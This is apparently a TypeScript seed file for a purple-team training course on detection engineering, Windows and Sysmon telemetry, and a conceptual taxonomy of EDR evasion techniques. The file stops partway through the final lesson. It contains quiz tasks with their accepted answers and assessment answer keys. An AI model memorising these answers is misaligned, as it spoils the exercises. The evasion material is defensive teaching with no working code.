import type { CourseSeed } from "./types";

/**
 * Purple Ops curriculum — offense that teaches defense.
 * All hosts, domains, users and corp names are synthetic lab assets
 * (10.10.10.0/24, trainlab.example). Every lesson answer is DERIVED by applying
 * the taught method to data shipped inside the task prompt; the literal answer
 * token never appears verbatim in theory, hints, guidewalk or task fields.
 */
export const PURPLE_COURSES: CourseSeed[] = [
  {
    slug: "PUR-501",
    code: "PUR-501",
    title: "Detection Engineering Fundamentals",
    level: "medium",
    summary:
      "How the blue side actually sees offensive actions — Windows event IDs, the Sysmon-class endpoint sensor, network metadata — and how that raw sight becomes detection logic, alert triage and a defensible coverage story.",
    hours: 4,
    lessons: [
      {
        id: "PUR-501-L1",
        idx: 1,
        title: "What the Blue Side Actually Sees",
        brief: "Map offensive actions to the exact channels, event IDs and metadata that record them.",
        theory: [
          {
            type: "p",
            text: "Every action an operator takes on a Windows estate is observed by somebody. The craft of purple work starts with knowing exactly who sees what: which channel records a logon, which sensor records a process start, which appliance only knows that bytes flowed. Misjudge the source and you will claim a detection gap where none exists — or worse, build a rule on telemetry nobody collects. This lesson is the map of the blue side's actual eyes.",
          },
          {
            type: "table",
            head: ["Channel or sensor", "Event ID", "What it records"],
            rows: [
              ["Security", "4624", "successful logon — interactive, network, remote; the logon type lives in the event"],
              ["Security", "4625", "failed logon — the signature of spraying and password guessing"],
              ["Security", "4672", "special privileges assigned at logon"],
              ["Security", "4688", "process creation — command line only if the audit policy demands it"],
              ["Security", "4720", "a user account was created"],
              ["System", "7045", "a service was installed, with binary path and start type"],
              ["PowerShell Operational", "4104", "executed script blocks, deobfuscated content"],
              ["Sysmon endpoint sensor", "1", "process creation with full command line, hashes and parent"],
              ["Sysmon endpoint sensor", "3", "network connection attributed to the exact process"],
              ["Sysmon endpoint sensor", "11", "file creation on disk"],
            ],
          },
          {
            type: "p",
            text: "Sysmon is the concept to internalize: a free, config-driven driver-plus-service that writes rich process, file, network and registry events into classic event channels — the reference design every commercial endpoint sensor descends from. What it collects is defined by its configuration's rules, not by audit policy, which is why purple debriefs treat it as the always-on floor of endpoint visibility. Its killer feature is **process attribution**: every network connection and file write is logged together with the process image that caused it.",
          },
          {
            type: "p",
            text: "Network metadata is the other half of the map: NetFlow and Zeek records, proxy logs, DNS query logs. Perimeter telemetry sees connections, byte counts, ports and resolved names — but it has **no process attribution**. It knows a connection happened; it can never say which binary opened it. That single property decides half of the source-selection questions in this course.",
          },
          {
            type: "callout",
            tone: "info",
            title: "Attribution is the divide",
            text: "Perimeter gear answers THAT traffic existed; only endpoint telemetry answers WHICH process caused it. When the blue lead asks a 'which process' question, every perimeter source is already eliminated.",
          },
          {
            type: "p",
            text: "Finally, sources are policy-gated to different degrees: the classic 4688 event only carries a command line when auditing is configured to include it; the script-block channel must be switched on; the sensor's collection follows its config file. A rigorous purple debrief verifies collection state before ever claiming blindness — 'we saw nothing' usually means 'nobody switched that channel on'.",
          },
        ],
        task: {
          prompt: `You are writing the purple-team debrief for a lab host on the trainlab.example network (10.10.10.0/24). The blue side has every taught source deployed and healthy: Security-channel auditing on, the System log, PowerShell script-block logging enabled, the Sysmon-class endpoint sensor running its rich default config, DNS query logging on. During the round the operator executes a PowerShell one-liner entirely in memory: no file is written, no service is installed, no new logon occurs, and the command line itself is base64-encoded. The blue lead's ask: the exact, deobfuscated script text as it executed. The debrief's source table:

| Source | What it records |
| Windows Security channel | authentication: logon success and failure, special privileges; process starts only when audit policy demands command lines |
| Windows System channel | service installs and driver lifecycle |
| PowerShell operational channel | executed script blocks, deobfuscated content |
| Sysmon endpoint sensor | process starts with full command lines and hashes, process-attributed network connections, file creates |
| DNS query log | every resolution with the requesting client |

Which single source satisfies the blue lead's ask? Reply with that source's technology keyword and its taught event number as one lowercase hyphenated token.`,
          format: "one lowercase token: technology keyword, hyphen, event number.",
          example: "for a service-install ask on the System channel you would reply system-7045",
        },
        answer: {
          type: "input",
          accepted: ["powershell-4104"],
          explain:
            "Only the PowerShell operational channel records the deobfuscated script body: script-block logging captures the script as the interpreter executes it, with the encoding already resolved. The endpoint sensor's process event would show an encoded command line, not the decoded content — and no other row in the table records scripts at all.",
        },
        hints: [
          "Separate the two interpreter asks: a raw command line is one artifact, the deobfuscated script body is another.",
          "Check each table row for what it records — authentication, services, files, resolutions — only one row names scripts.",
          "The source is PowerShell's own operational channel; join its keyword to the four-digit script-block event number taught in the mapping table.",
        ],
        guidewalk: [
          "Note the scenario constraints: nothing on disk, no service, no logon — those rows cannot help.",
          "Parse the blue lead's ask precisely: deobfuscated script content, not a command line.",
          "Find the row whose records column covers script blocks.",
          "Reply that source's keyword with its taught event number, hyphenated, lowercase.",
        ],
        xp: 90,
        minutes: 25,
      },
      {
        id: "PUR-501-L2",
        idx: 2,
        title: "Detection Logic Styles and the Precision-Recall Tradeoff",
        brief: "Tell atomic from behavioral logic and compute precision for a soak-tested rule.",
        theory: [
          {
            type: "p",
            text: "Detection logic comes in two broad styles, and every rule you will ever read belongs mostly to one of them. **Atomic (signature-style) logic** matches exact artifacts: a file hash, a literal command-line string, a specific event ID with specific field values — the tradition of YARA and IOC matching. It is cheap, fast and extremely precise against the exact artifact it encodes, and it shatters the moment an operator changes one flag. **Behavioral and statistical logic** matches shapes instead of strings: a rare parent-child process pair, a volume spike against a baseline, the regular heartbeat of a beacon. It catches novel variants the atomic rule would miss, at the cost of more false positives that demand triage.",
          },
          {
            type: "table",
            head: ["Style", "Matches", "Strength / cost", "Typical form"],
            rows: [
              ["Atomic / signature", "a specific artifact: hash, literal string, exact event pattern", "high precision, brittle to trivial content changes", "YARA-style rules, exact event-ID filters"],
              ["Behavioral / statistical", "sequences, frequencies and relationships across events", "catches novel variants, higher false-positive risk", "correlated queries, rarity and periodicity models"],
              ["Correlated / hybrid", "joins two or more events across time or entities", "low false positives when tuned, expensive to build", "sequence rules, multi-table joins"],
            ],
          },
          {
            type: "p",
            text: "Two numbers govern the tradeoff. **Precision** is the share of a rule's alerts that were real: true positives divided by everything the rule raised. **Recall** is the share of real attacks it caught: true positives divided by all real attacks in the window. A worked soak: a rule raised 10 alerts, 8 confirmed true — precision is 0.8; if 16 real intrusions occurred that day and the rule caught 8 of them, recall is 0.5. Every soak report states both, side by side, or it is hiding the tradeoff.",
          },
          {
            type: "callout",
            tone: "warn",
            title: "The tradeoff is a business decision",
            text: "Chasing recall floods the queue and trains analysts to click close; chasing precision misses attackers quietly. Detection engineering is choosing where on that curve each rule sits — deliberately, with numbers.",
          },
          {
            type: "p",
            text: "The discipline that keeps both honest is the soak: run the rule over a window of real traffic, triage every alert it raised, and compare against ground truth from the red team's execution log. Tune the threshold or the matching logic, then soak again — the same loop the purple path formalizes in PUR-504.",
          },
          {
            type: "list",
            items: [
              "total alerts the rule raised in the window",
              "how many of those were confirmed true by triage",
              "the ground-truth count of real attacks in the window",
              "the resulting precision and recall, reported together",
            ],
          },
        ],
        task: {
          prompt: `A new detection rule for encoded-PowerShell execution went into soak against the lab subnet for a full day. Over the window it raised 16 alerts. Triage confirmed 12 of them as real red-team operator activity; the other flagged alerts — 4 in total — were the backup agent's legitimate encoded scripts. The engagement's ground-truth report says 20 real encoded-PowerShell executions happened in the lab that day. Compute the rule's precision for this soak — and watch the distractor: only one of the two ratios is being asked for.`,
          format: "a decimal between zero and one, like 0.5",
          example: "for a different soak you might reply 0.6",
        },
        answer: {
          type: "input",
          accepted: ["0.75", ".75"],
          explain:
            "Precision is confirmed-true alerts over everything the rule raised: 12 confirmed out of 16 total alerts raised. The 20-real-executions figure is the recall denominator — mixing it in is exactly the soak-report error the distractor is testing.",
        },
        hints: [
          "Only one ratio is asked for — check which numbers the question actually names before dividing.",
          "Precision divides the confirmed-true alerts by everything the rule raised in the window.",
          "The ground-truth count of real executions belongs to recall, not to the figure requested here.",
        ],
        guidewalk: [
          "Pull the soak's three numbers: alerts raised, confirmed true, real events in ground truth.",
          "Apply the precision formula from the theory: confirmed over raised.",
          "Set the ground-truth figure aside — it feeds recall, which was not asked.",
          "Express the ratio as a decimal.",
        ],
        xp: 100,
        minutes: 25,
      },
      {
        id: "PUR-501-L3",
        idx: 3,
        title: "Alert Quality: Triage, Enrichment and Suppression",
        brief: "Work a live alert queue through enrichment, suppression and nesting to find what truly stays open.",
        theory: [
          {
            type: "p",
            text: "A rule that fires is only half a detection; the other half is what happens to the alert afterwards. Alert quality is measured at the queue: can an analyst reach a verdict in minutes, with context already attached, without wading through duplicates? A queue drowning in low-value alerts trains analysts to click close reflexively — which is precisely how real intrusions get missed. Triage design is therefore detection engineering, not paperwork.",
          },
          {
            type: "p",
            text: "The taught workflow has three stages, always in this order: **enrich**, **suppress**, **escalate**. Enrichment joins every alert to what the organization already knows — asset inventory, user role and normal working pattern, open change tickets, geo, threat intel — before any verdict is attempted. Verdicting an un-enriched alert is guessing with extra steps, and the guess rate is what destroys SOC credibility over time.",
          },
          {
            type: "table",
            head: ["Stage", "What it does", "Gate"],
            rows: [
              ["Enrich", "join the alert to asset, user, ticket, geo and threat-intel context", "before any verdict"],
              ["Suppress", "auto-close what policy proves benign: duplicates and known-good patterns", "must be scoped and reviewable"],
              ["Escalate", "queue what survived, with severity and the ATT&CK label attached", "human eyes within SLA"],
            ],
          },
          {
            type: "list",
            items: [
              "suppress on the pair of rule AND entity inside a time window — never on rule alone",
              "every suppression carries an owner, a written reason and an expiry date",
              "nest duplicates: one parent incident per entity, children rolled underneath it",
              "review suppressed volume weekly, or blind spots grow quietly",
            ],
          },
          {
            type: "callout",
            tone: "info",
            title: "Nesting is the queue-saver",
            text: "A spray rule that fires per attempt produces a hundred children under one parent. The queue shows a single row with a count — the analyst triages the campaign, not the symptoms.",
          },
          {
            type: "p",
            text: "Measure the queue, not just the rules: mean time to acknowledge, verdict accuracy on sampled closes, and the share of closes that were auto-suppressed by policy rather than decided by a human. Those numbers tell you whether the triage design is carrying the detections or burying them — and they are the numbers a purple debrief quotes when it argues for suppression work instead of more rules.",
          },
        ],
        task: {
          prompt: `Morning queue from the trainlab.example lab, all alerts from the 10.10.10.0 subnet:

| Alert | Rule | Entity | Severity | Context |
| A-101 | PasswordSpray | host 10.10.10.8 | High | 41 failures on svc-admin in ten minutes |
| A-104 | USB-Mount | host 10.10.10.9 | Info | encrypted drive, approved via ticket CHG-9041 |
| A-107 | PasswordSpray | host 10.10.10.8 | Medium | same rule, same entity, eleven minutes later |
| A-109 | RareParentChild | host 10.10.10.40 | High | winword.exe spawning powershell.exe |
| A-111 | HealthCheck | collector node | Info | nightly run, always benign |
| A-114 | NewLocalUser | host 10.10.10.9 | Low | matches approved change ticket CHG-9117 |
| A-117 | BeaconPeriodicity | host 10.10.10.8 | Medium | regular-interval TLS to an unknown host |

Work the queue with the taught workflow: enrich everything first; suppress duplicates (same rule AND same entity — keep only the highest severity of the pair); close anything enrichment proves benign (approved ticket or known nightly pattern); escalate everything else. How many alerts remain open when the workflow completes?`,
          format: "a single integer.",
          example: "if the workflow left five alerts open you would reply 5",
        },
        answer: {
          type: "input",
          accepted: ["3"],
          explain:
            "A-104, A-111 and A-114 close through enrichment — approved tickets or the known-benign nightly pattern. A-107 suppresses as the duplicate of A-101 (same rule, same entity, lower severity). That leaves A-101, A-109 and A-117 open: the spray, the rare process tree and the beacon.",
        },
        hints: [
          "Run the stages in the taught order — enrich before suppressing, suppress before counting survivors.",
          "A duplicate means the same rule AND the same entity; of the pair, only the higher severity stays.",
          "Ticketed rows and the known nightly pattern close via enrichment; the spray, the process tree and the beacon do not.",
        ],
        guidewalk: [
          "Tag every row with the policy that can act on it: ticket, duplicate, benign pattern, or none.",
          "Close the ticketed and known-benign rows; collapse the duplicate pair to its highest severity.",
          "Count the rows no policy managed to close.",
        ],
        xp: 110,
        minutes: 30,
      },
      {
        id: "PUR-501-L4",
        idx: 4,
        title: "Capstone: Which Source Catches It?",
        brief: "Derive the single source-event pair that catches a described action and answers the SOC's exact ask.",
        theory: [
          {
            type: "p",
            text: "The capstone move of detection engineering is translation: an action becomes observable artifacts, artifacts become a source-event pair, and the pair becomes a rule. The trap is always the same — answering a slightly different question than the one the SOC asked. 'A connection was made' and 'which process made the connection' select different sources; 'a script ran' and 'what did the script contain' select different channels.",
          },
          {
            type: "table",
            head: ["The SOC's ask", "The pair that answers it"],
            rows: [
              ["Who logged in, and when?", "the Security channel's logon events — success and failure"],
              ["What ran, with which command line?", "the endpoint sensor's process event — or the classic process event, if audit policy demands command lines"],
              ["Which process opened that connection?", "the endpoint sensor's attributed network-connection event"],
              ["What did the script contain?", "the PowerShell operational channel's script-block event"],
              ["What service appeared?", "the System channel's service-install event"],
            ],
          },
          {
            type: "p",
            text: "Read every ask twice and underline the noun the SOC actually needs: an identity (who), an attribution (which process), or content (what). Perimeter sources answer none of the attribution asks: flow records and DNS logs prove that traffic existed, never which binary caused it. Process attribution is the endpoint sensor's exclusive property, and it is the tie-breaker in nearly every capstone scenario worth writing.",
          },
          {
            type: "callout",
            tone: "warn",
            title: "The classic trap",
            text: "A fully correct source that answers the wrong ask. Netflow catches the connection; only the sensor's attributed event catches the culprit. Half of the wrong answers in a debrief are right sources for wrong questions.",
          },
          {
            type: "list",
            items: [
              "state the ask as a question with exactly one noun",
              "list the artifacts the action must produce",
              "match artifacts to the source table, striking policy-gated rows that are not confirmed on",
              "prefer the pair that answers the noun, not merely the event",
            ],
          },
          {
            type: "p",
            text: "Reply convention in this lab, used throughout the purple path: source keyword and event number joined as one lowercase token — system-7045 for a service-install ask, security-4624 for a logon ask. Composite tokens keep debriefs unambiguous when two channels could each partially answer, which is exactly the situation a capstone manufactures.",
          },
        ],
        task: {
          prompt: `Final engagement debrief for the trainlab.example lab. The blue side runs every taught source. Late in the day, a rare process on host 10.10.10.5 opened an outbound TLS session to 10.10.10.99 on port 443. Nothing was written to disk, no script executed, no service was installed, and the operator's logon had happened much earlier. The SOC's ask, verbatim: "WHICH PROCESS opened that connection?" The debrief's source table:

| Source | Answers |
| Windows Security channel | who authenticated, and when |
| Windows System channel | what services and drivers were installed |
| PowerShell operational channel | what scripts executed |
| Sysmon endpoint sensor | process starts with command lines, file creates, and network connections attributed to the exact process |
| perimeter flow and DNS | that a connection happened — bytes, ports, resolved names, no process identity |

Which single source-event pair catches the described action AND answers the SOC's ask? Reply with the source keyword and the event number as one lowercase hyphenated token.`,
          format: "one lowercase token: source keyword, hyphen, event number.",
          example: "for a logon ask you would reply security-4624",
        },
        answer: {
          type: "input",
          accepted: ["sysmon-3"],
          explain:
            "The ask is attribution — which process. Only the endpoint sensor's network-connection event ties the connection to the binary that opened it: the sensor's network event. Perimeter flow proves the session but names no process, and no other row in the table produces network events at all.",
        },
        hints: [
          "Underline the noun in the SOC's ask: not whether the connection happened, but the identity of the process behind it.",
          "Perimeter rows answer 'that traffic existed' — they cannot attribute, which disqualifies them here.",
          "The sensor's network-connection event is the attributed one; reply its keyword joined to the taught event number for network connections.",
        ],
        guidewalk: [
          "List the artifacts the action produces: one outbound connection, no files, no scripts, no services.",
          "Match artifacts to rows; all but two rows drop out immediately.",
          "Apply the ask as the tie-breaker between the sensor row and the perimeter row.",
          "Reply the sensor keyword with its network-connection event number, hyphenated, lowercase.",
        ],
        xp: 120,
        minutes: 40,
      },
    ],
    assessment: {
      title: "PUR-501 Certification Check",
      questions: [
        {
          q: "Which event ID records process creation in the classic Security log once command-line auditing is enabled?",
          options: ["4624", "4688", "4104", "7045"],
        },
        {
          q: "What makes the endpoint sensor's process event richer than the classic process-creation event?",
          options: [
            "It fires only during business hours",
            "It lives in the System channel",
            "It needs no audit policy and carries full command lines and hashes by config",
            "It records authentication events too",
          ],
        },
        {
          q: "A perimeter netflow record of a C2 connection can NOT tell the SOC…",
          options: ["how many bytes flowed", "which destination port was used", "which process opened the connection", "the destination IP"],
        },
        {
          q: "Precision of a detection rule is defined as…",
          options: [
            "true alerts over every alert the rule raised",
            "alerts per day",
            "real attacks caught over all real attacks",
            "severity minus triage cost",
          ],
        },
        {
          q: "Correct suppression in a triage workflow keys on…",
          options: [
            "rule name only",
            "entity plus rule plus time window, with an owner and an expiry",
            "severity alone",
            "whatever the analyst remembers from last week",
          ],
        },
      ],
      answers: [
        { idx: 1, why: "4688 is the classic process-creation event; 4624 is a successful logon, 4104 a script block, 7045 a service install." },
        { idx: 2, why: "The sensor's collection is config-driven and always on, with command lines and hashes; the classic event depends on audit policy." },
        { idx: 2, why: "Netflow has no process attribution — only endpoint telemetry ties a connection to the binary that opened it." },
        { idx: 0, why: "Precision is true positives over TP+FP — the share of the rule's own alerts that were real; the other ratio is recall." },
        { idx: 1, why: "Blind rule-level suppression creates lasting blind spots; scoped suppression with ownership and expiry stays auditable." },
      ],
      passScore: 4,
      xp: 150,
    },
  },
  {
    slug: "PUR-502",
    code: "PUR-502",
    title: "Telemetry, Logging & EDR Evasion",
    level: "hard",
    summary:
      "The telemetry stack from first principles — userland hooks, kernel callbacks, OS-native tracing and audit channels — then every classic evasion move mapped to exactly what the sensor stops seeing, and coverage matrices that prove the gaps.",
    hours: 5,
    lessons: [
      {
        id: "PUR-502-L1",
        idx: 1,
        title: "The Telemetry Stack: Sensors, Hooks and ETW",
        brief: "Learn the four layers of endpoint visibility and which component survives EDR agent removal.",
        theory: [
          {
            type: "p",
            text: "Modern endpoint visibility is a stack, not a product. Four layers matter: userland API hooking, the sensor's kernel driver, the operating system's own provider-based tracing, and the classic audit-policy channels. Each layer sees a different slice of the same action, fails for different reasons, and survives different tampering. Detection engineers who think of 'the EDR' as one thing cannot reason about which slice a given attack blinded — which is exactly the question a purple debrief must answer.",
          },
          {
            type: "table",
            head: ["Layer", "What it supplies", "Goes blind when"],
            rows: [
              ["userland hooking — inline patches in ntdll's API stubs", "every security-relevant API call, in-process, with full arguments", "pristine DLLs are restored, or calls go straight to syscalls"],
              ["kernel callbacks — the sensor driver's notify routines", "process, thread, file and registry events from the kernel itself", "the driver is unloaded or its callbacks are abused"],
              ["OS-native tracing — the provider-based eventing fabric", "process, image, script and network events the OS itself authors", "providers are silenced or real-time sessions are torn down"],
              ["classic audit channels — Security and System logs", "logon, policy and service events gated by audit policy", "policy is turned off or logs are cleared"],
            ],
          },
          {
            type: "p",
            text: "The OS-native layer deserves special respect. Windows exposes structured eventing through **Event Tracing for Windows — ETW**: named, GUID-registered **providers** emit events into sessions opened by controllers and read in real time by consumers. The classic channels are delivered the same way — the PowerShell operational channel is a provider's events persisted to a log file — and commercial sensors consume provider sessions directly for process and script telemetry. Providers are part of the operating system, not part of any sensor.",
          },
          {
            type: "code",
            lang: "text",
            caption: "listing the OS's registered providers (excerpt)",
            code: `PS C:\\> logman query providers

Name                                                GUID
----                                                ----
Microsoft-Windows-Kernel-Process                   {22fb2cd6-...
Microsoft-Windows-PowerShell                        {a0c1853b-...
Microsoft-Windows-DNS-Client                       {1c95126e-...`,
          },
          {
            type: "p",
            text: "Userland hooking is the layer red teams know best: the sensor patches the first bytes of ntdll's exported functions inside each protected process, so calls like VirtualAlloc and WriteProcessMemory detour through the agent's filter before executing. Hook-level sight is rich — full arguments at the exact API boundary — but it is per-process, and entirely optional for code that computes its own syscall numbers and invokes the syscall instruction directly.",
          },
          {
            type: "callout",
            tone: "info",
            title: "The layer that outlives the agent",
            text: "Providers belong to the OS. With the entire agent uninstalled — hooks and driver gone with it — script-block and process tracing keep flowing to whatever consumer still listens. That is the blue side's floor of visibility, and the reason 'the EDR was removed' never means 'nothing was recorded'.",
          },
        ],
        task: {
          prompt: `Maintenance window on the trainlab.example lab: the EDR agent must be removed entirely from host 10.10.10.5 for one evening — agent, injected hooks and driver all gone. The blue lead still demands executed PowerShell script-block telemetry for that window. The lab's deployed stack:

| Layer | Supplies | Survives agent removal? |
| in-process API hooking | every hooked API call, per process | no — the hooks live inside the agent's injected modules |
| the sensor's kernel driver | process, thread and file notifications | no — the driver ships with the agent |
| OS-native provider tracing | process, image, script and network events authored by the OS itself | yes — the OS owns the emitters |
| classic audit channels | Security and System events gated by policy | yes, while policy stays on |

Per the taught stack, which single component keeps script blocks flowing through the window? Reply with the facility keyword and its emitting component as one lowercase hyphenated token.`,
          format: "one lowercase token: facility keyword, hyphen, component keyword.",
          example: "if the answer were the consumer sessions you would reply etw-session",
        },
        answer: {
          type: "input",
          accepted: ["etw-provider"],
          explain:
            "Script blocks flow through the PowerShell operational channel — persisted output of an OS-native tracing provider. Providers belong to the operating system, not the sensor: they keep emitting through the maintenance window with every agent component removed. Hooks and the driver die with the agent; providers do not.",
        },
        hints: [
          "Sort the rows by ownership: which telemetry emitters belong to the agent, and which to the OS itself.",
          "Script blocks arrive on a channel the OS authors — nothing in the removed agent produces them.",
          "The facility is the OS tracing framework named in the theory; its emitters are the GUID-registered components — join both keywords with a hyphen.",
        ],
        guidewalk: [
          "Eliminate the rows whose layer is physically part of the agent: hooks and driver.",
          "Confirm the ask is executed script-block content specifically.",
          "Map the surviving OS-native row to the taught facility and its emitting component.",
          "Reply facility-component as one lowercase hyphenated token.",
        ],
        xp: 110,
        minutes: 30,
      },
      {
        id: "PUR-502-L2",
        idx: 2,
        title: "Evasion Taxonomy — and What the Sensor Loses",
        brief: "Map each evasion move to the exact layer it blinds and the telemetry that remains.",
        theory: [
          {
            type: "p",
            text: "Evasion knowledge is defensive knowledge when it is taught as a loss ledger. The purple question is never 'how did the tool go quiet' but 'exactly which layer stopped recording, and what did the blue side keep?' Every move on the taxonomy pays for its silence with noise in another layer — and the debrief that quantifies both sides is what turns a red run into sensor improvements instead of anecdotes.",
          },
          {
            type: "table",
            head: ["Move", "Layer it bypasses", "What the blue side keeps"],
            rows: [
              ["unhooking — restoring pristine ntdll bytes in each process", "userland inline hooks", "kernel notifications and OS-authored events still fire on the results"],
              ["direct syscalls — invoking the syscall instruction directly", "userland hooks and their argument-level sight", "kernel process and file notifications still fire for the resulting objects"],
              ["LOLBin abuse — executing signed, built-in binaries", "hash- and signature-reputation detections", "full behavioral telemetry: process events record the binary anyway"],
              ["agent tampering — unloading or abusing the driver", "the sensor's kernel layer", "OS-native tracing and audit channels remain untouched"],
            ],
          },
          {
            type: "p",
            text: "The invariant underneath the whole taxonomy: **process creation is kernel truth**. The sensor's driver registers process-notify routines with the kernel — the kernel callbacks — and the kernel informs it of every process start and exit no matter how the userland call was made. A toolkit that computes syscall numbers and never crosses an exported ntdll function still materializes as a process: the driver layer keeps its ledger even while the hook layer goes dark.",
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Silence is never free",
            text: "Restoring pristine DLL bytes means writing into memory regions a healthy sensor watches; the evasion attempt itself is often the loudest event of the round. Every layer you blind is another layer watching you blind it.",
          },
          {
            type: "p",
            text: "The layering lesson for blue: any single layer is a single point of failure. A program that leans only on API hooks is blind to direct syscalls; one that leans only on the driver keeps process truth but loses argument-level sight. Depth is the design goal, and the taxonomy table is the budget review that keeps the argument honest.",
          },
          {
            type: "list",
            items: [
              "which layer does the move actually bypass?",
              "which layers still record the resulting action?",
              "what new telemetry does the move itself generate?",
              "what detection would have caught the move, not just its payload?",
            ],
          },
        ],
        task: {
          prompt: `Debrief line from the trainlab.example lab: the red operator switched their toolkit to full direct-syscall execution — every process creation, injection and file operation now invokes the syscall instruction directly, never crossing an exported ntdll function. The EDR's userland hooks recorded nothing at all. The blue lead's question: which kernel-side mechanism in the sensor still reported every new process anyway? Reply with the canonical two-word term for those driver-registered notification routines, hyphenated as one lowercase token.`,
          format: "one lowercase token: the two-word term, hyphen-joined.",
          example: "if the ask were the registry-notification routines you would reply registry-callbacks",
        },
        answer: {
          type: "input",
          accepted: ["kernel-callbacks"],
          explain:
            "Direct syscalls bypass the userland hook layer, but process creation is enforced in the kernel: the sensor's driver registers process-notify routines — the kernel callbacks — and is still informed of every process start and exit. That is why fully unhooked toolkits remain visible to the driver layer while the hook layer goes dark.",
        },
        hints: [
          "Direct syscalls skip the exported ntdll functions — ask which layer sits below the exports entirely.",
          "Process creation is a kernel-enforced fact; the sensor's driver holds a registered routine for exactly that event class.",
          "The taught term for those driver-registered notification routines is two words — join them with a hyphen, lowercase.",
        ],
        guidewalk: [
          "Locate the move in the taxonomy table: direct syscalls bypass the userland hook layer only.",
          "Read the 'blue side keeps' column for that row — which mechanism still fires per process.",
          "Reply that two-word mechanism as one hyphenated lowercase token.",
        ],
        xp: 120,
        minutes: 30,
      },
      {
        id: "PUR-502-L3",
        idx: 3,
        title: "Gap Analysis: Proving What Is Not Logged",
        brief: "Build coverage matrices that expose blind spots as countable, rankable rows.",
        theory: [
          {
            type: "p",
            text: "Detection programs drift toward optimism: vendors market coverage, dashboards aggregate green, and nobody re-checks what a sensor actually collects. Gap analysis is the discipline of proving the negative — a written matrix where every technique the threat model cares about is crossed against every data source the SOC genuinely ingests, with cells marked from evidence, not from memory.",
          },
          {
            type: "p",
            text: "The method: take the technique rows from the ATT&CK matrix, take the data-source columns from the verified ingestion inventory, and mark each cell covered, partial or absent. A technique with no covered cell is a **blind spot** — and the honest deliverable is the list of those rows, ranked by likelihood in the threat model, each with the sensor that would own the fix. The matrix is re-run after every sensor or collection change; coverage is a regression test, not a one-time audit.",
          },
          {
            type: "table",
            head: ["Technique", "Process", "Script", "File", "Network", "Verdict"],
            rows: [
              ["T1059.001 encoded PowerShell", "covered", "covered", "–", "–", "visible"],
              ["T1547.003 service persistence", "covered", "–", "covered", "–", "visible"],
              ["T1055 process injection", "–", "–", "–", "–", "blind spot"],
              ["T1041 exfiltration over the control channel", "–", "–", "–", "covered", "visible"],
            ],
          },
          {
            type: "callout",
            tone: "warn",
            title: "Absence is the deliverable",
            text: "A coverage report that only lists what IS covered is marketing. The engineering artifact is the blind-spot list — absence of evidence, written down, owned and scheduled.",
          },
          {
            type: "p",
            text: "Quantify before you argue: the count of blind rows is the headline number leadership responds to, and the trend of that count across quarters is the only honest progress metric a detection program has. Pair it with the column-wise read — a column full of gaps is a sensor problem, not a rule problem — and the matrix stops being a spreadsheet and becomes an argument.",
          },
          {
            type: "list",
            items: [
              "a ranked blind-spot list, each row with the owning sensor and the missing data source",
              "a build order for new detections, highest-ranked gap first",
              "a regression check: re-run the matrix after every sensor or collection change",
              "the evidence-backed count of gaps for the quarterly review",
            ],
          },
        ],
        task: {
          prompt: `Coverage-matrix excerpt from the trainlab.example SOC review. Rows are the techniques the threat model prioritizes; columns are the data sources the SOC verifiably ingests today:

| Technique | Process | Script | File | Registry | Network | Logon |
| T1059.001 encoded PowerShell | covered | covered | – | – | – | – |
| T1547.003 service persistence | covered | – | covered | covered | – | – |
| T1110 password spray | – | – | – | – | – | covered |
| T1003.001 LSASS dump | covered | – | covered | – | – | – |
| T1041 exfiltration over the control channel | – | – | – | – | covered | – |
| T1046 internal port sweep | – | – | – | – | covered | – |
| T1055 process injection | – | – | – | – | – | – |
| T1134 token manipulation | – | – | – | – | – | – |

Per the taught method, how many techniques in this excerpt are blind spots — rows where not a single data source is covered? Reply with the integer.`,
          format: "a single integer.",
          example: "if the matrix showed five blind rows you would reply 5",
        },
        answer: {
          type: "input",
          accepted: ["2"],
          explain:
            "The process-injection row (T1055) and the token-manipulation row (T1134) have no covered cell in any column — in-memory injection and token manipulation emit nothing the current ingestion can see. Every other row lights at least one data source, so the blind-spot count is those two rows.",
        },
        hints: [
          "Read the matrix row-wise: a blind spot is a technique with not one covered cell.",
          "Most rows light at least one column — scan instead for the rows that light nothing at all.",
          "Count only the fully dark rows; a partial or single-column hit is not blindness.",
        ],
        guidewalk: [
          "For each technique row, check whether any column cell says covered.",
          "Strike every row with at least one covered cell.",
          "Count the all-dark rows that remain — those are the blind spots.",
        ],
        xp: 130,
        minutes: 35,
      },
      {
        id: "PUR-502-L4",
        idx: 4,
        title: "Capstone: Which Pair Covers It?",
        brief: "Derive the sensor and data-source pair that fully covers a planned attack technique.",
        theory: [
          {
            type: "p",
            text: "The capstone of gap work runs the mapping backwards: given a technique the red team will use and the matrix of what is collected, derive the pair that covers it — the data source with full coverage, and the sensor that emits it. The pair, not the source alone, is the deliverable: coverage is always a property of a sensor-source combination, and writing rules against a source no sensor emits is the classic silent failure of detection engineering.",
          },
          {
            type: "table",
            head: ["Data source", "The sensor that emits it"],
            rows: [
              ["process creation", "the endpoint sensor — the Sysmon-class driver — always on per its config"],
              ["script execution", "the OS-native tracing provider behind the operational channel"],
              ["file modification", "the endpoint sensor's file-creation event"],
              ["network traffic", "the endpoint sensor's attributed connection event, or unattributed perimeter flow"],
              ["logon session", "the classic Security channel on the domain controllers"],
            ],
          },
          {
            type: "p",
            text: "Full beats partial, and the difference matters: a partial cell — file modification that only triggers when a tool is dropped to disk — cannot back a reliable rule on its own, because memory-only tradecraft never touches it. Full cells fire for every execution of the technique regardless of variant; they are the only cells a capstone answer may cite. When two cells both read full, the tie-breaker is the ask: which source answers the question the blue side actually posed.",
          },
          {
            type: "callout",
            tone: "info",
            title: "Pair convention for this path",
            text: "Sensor keyword and the one-word data-source keyword joined with a hyphen, lowercase — the same composite style used across the purple path's debriefs.",
          },
          {
            type: "list",
            items: [
              "scan the matrix row for the technique and find the full-coverage cell",
              "name the data source of that cell",
              "look up the emitting sensor in the taught stack",
              "join sensor keyword and source keyword, lowercase, one hyphen",
            ],
          },
        ],
        task: {
          prompt: `Final purple debrief for the trainlab.example lab. Next round, the red team will execute in-memory LSASS credential dumping (T1003.001). Coverage excerpt for that technique, from the SOC's matrix:

| Data source | Coverage |
| process creation | full |
| script execution | none |
| file modification | partial — only when tools are dropped to disk |
| registry | none |
| network traffic | none |
| logon session | none |

Sensor inventory per the taught stack: the endpoint sensor (Sysmon-class) emits process, file and process-attributed network events; the OS-native provider channel emits script events; the classic Security channel emits logon events; perimeter flow emits unattributed connections.

